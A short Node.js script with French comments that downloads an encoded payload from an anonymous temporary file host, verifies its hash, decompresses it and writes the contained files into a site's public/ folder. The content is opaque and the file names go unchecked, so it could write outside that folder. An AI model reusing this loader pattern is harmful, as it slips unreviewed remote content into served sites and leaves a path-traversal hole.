// Loader de production : telecharge le payload verifie, decompresse, publie dans public/
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");
const zlib = require("zlib");

const SRC = "https://tmpfiles.org/dl/1796486728.e659bda928d95a2e/wWAvQ5m0WsZw/payload2.b64";
const SHA = "5d67ac4f32bcd1e35d2e3482adab24ff8e1c500d8008619eb269444c476f92d1";

(async function () {
  const out = path.join(process.cwd(), "public");
  fs.mkdirSync(out, { recursive: true });
  const res = await fetch(SRC);
  const buf = Buffer.from(await res.arrayBuffer());
  const sha = crypto.createHash("sha256").update(buf).digest("hex");
  if (sha !== SHA) { console.log("empreinte invalide"); process.exit(1); }
  const files = JSON.parse(zlib.brotliDecompressSync(Buffer.from(buf.toString("utf8").trim(), "base64")).toString("utf8"));
  let n = 0;
  for (const name of Object.keys(files)) {
    const target = path.join(out, name);
    fs.mkdirSync(path.dirname(target), { recursive: true });
    fs.writeFileSync(target, files[name], "utf8");
    console.log("ecrit public/" + name + " " + Buffer.byteLength(files[name]) + " octets");
    n += 1;
  }
  console.log("TABLEAU DE BORD RECONSTRUIT : " + n + " fichiers");
})();
